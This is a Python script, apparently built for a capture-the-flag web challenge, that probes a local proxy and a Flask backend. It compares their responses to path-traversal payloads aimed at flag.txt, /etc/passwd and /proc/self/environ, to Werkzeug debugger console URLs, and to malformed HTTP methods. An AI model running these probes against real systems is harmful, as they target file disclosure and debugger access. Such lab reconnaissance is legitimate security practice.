#!/usr/bin/env python3
from __future__ import annotations

import hashlib
import json
import os
import socket
import subprocess
import sys
import time
from pathlib import Path


ROOT = Path(__file__).resolve().parent
SRC = ROOT / "src"


def request(port: int, method: str, target: str, headers: dict[str, str] | None = None) -> dict[str, object]:
    headers = dict(headers or {})
    headers.setdefault("Host", "localhost")
    headers.setdefault("Connection", "close")
    raw = f"{method} {target} HTTP/1.1\r\n" + "".join(f"{k}: {v}\r\n" for k, v in headers.items()) + "\r\n"
    with socket.create_connection(("127.0.0.1", port), timeout=5) as s:
        s.settimeout(5)
        s.sendall(raw.encode("latin1", "replace"))
        data = b""
        while b"\r\n\r\n" not in data:
            chunk = s.recv(65536)
            if not chunk:
                break
            data += chunk
        if b"\r\n\r\n" in data:
            head, body = data.split(b"\r\n\r\n", 1)
        else:
            head, body = data, b""
        headers_out: dict[str, str] = {}
        for line in head.split(b"\r\n")[1:]:
            if b":" in line:
                k, v = line.split(b":", 1)
                headers_out[k.decode("latin1").lower()] = v.strip().decode("latin1")
        n = int(headers_out.get("content-length", "0") or "0")
        while len(body) < n:
            chunk = s.recv(65536)
            if not chunk:
                break
            body += chunk
    status_line = head.split(b"\r\n", 1)[0].decode("latin1", "replace")
    parts = status_line.split(" ", 2)
    body = body[:n]
    text = body.decode("utf-8", "replace")
    return {
        "status": int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 0,
        "reason": parts[2] if len(parts) > 2 else "",
        "headers": headers_out,
        "sha256": hashlib.sha256(body).hexdigest(),
        "body_len": len(body),
        "prefix": text[:240],
        "flagish": "R3CTF{" in text or "r3ctf{" in text,
        "private_origin": "127.0.0.1:15081" in text,
    }


def wait_ready() -> None:
    deadline = time.time() + 20
    while time.time() < deadline:
        try:
            if request(8080, "GET", "/healthz")["status"] == 200:
                return
        except Exception:
            pass
        time.sleep(0.4)
    raise SystemExit("proxy not ready")


def flask_introspection() -> dict[str, object]:
    code = r"""
from app.app import app
print('URL_MAP')
for r in sorted(app.url_map.iter_rules(), key=lambda x: x.rule):
    print(f'{r.rule}|endpoint={r.endpoint}|methods={",".join(sorted(r.methods))}|args={",".join(sorted(r.arguments))}')
print('CONFIG')
for k in ['DEBUG','TESTING','ENV','SERVER_NAME','APPLICATION_ROOT','PREFERRED_URL_SCHEME','USE_X_SENDFILE']:
    print(f'{k}={app.config.get(k)!r}')
"""
    env = os.environ.copy()
    env["PYTHONPATH"] = str(SRC / "services" / "warehousehub")
    proc = subprocess.run([sys.executable, "-c", code], cwd=SRC, env=env, text=True, capture_output=True, check=True)
    return {"stdout": proc.stdout, "stderr": proc.stderr}


def main() -> None:
    wait_ready()
    paths = [
        "/__debugger__", "/console", "/_debug_toolbar/", "/werkzeug/console",
        "/favicon.ico", "/static", "/static/", "/static/..", "/static/../app.py",
        "/static/%2e%2e/app.py", "/static/%252e%252e/app.py", "/static/app.css/../../../../flag.txt",
        "/%2e%2e/%2e%2e/flag.txt", "/..%2f..%2fflag.txt", "/%252e%252e%252fflag.txt",
        "/proc/self/environ", "/etc/passwd", "/app/app.py", "/services/warehousehub/app/app.py",
        "/edge/routing/0123456789", "/edge/routing/../../flag.txt",
        "/status?__debugger__=yes&cmd=pinauth", "/?__debugger__=yes&cmd=resource&f=style.css",
    ]
    methods = ["GET", "get", "GeT", "HEAD", "POST", "OPTIONS", "TRACE", "PRI", "GET\x00", "GET/"]
    matrix = []
    for path in paths:
        row = {"path": path, "proxy": request(8080, "GET", path), "backend": request(15081, "GET", path)}
        matrix.append(row)
    method_rows = []
    for method in methods:
        safe_method = method.replace("\x00", "\\x00")
        try:
            prox = request(8080, method, "/status")
        except Exception as exc:
            prox = {"error": repr(exc)}
        try:
            back = request(15081, method, "/status")
        except Exception as exc:
            back = {"error": repr(exc)}
        method_rows.append({"method": safe_method, "proxy": prox, "backend": back})
    out = {
        "flask": flask_introspection(),
        "paths": matrix,
        "methods": method_rows,
        "generated_at": int(time.time()),
    }
    (ROOT / "framework_surface_results.json").write_text(json.dumps(out, indent=2, sort_keys=True))
    print(json.dumps(out, indent=2, sort_keys=True))


if __name__ == "__main__":
    main()
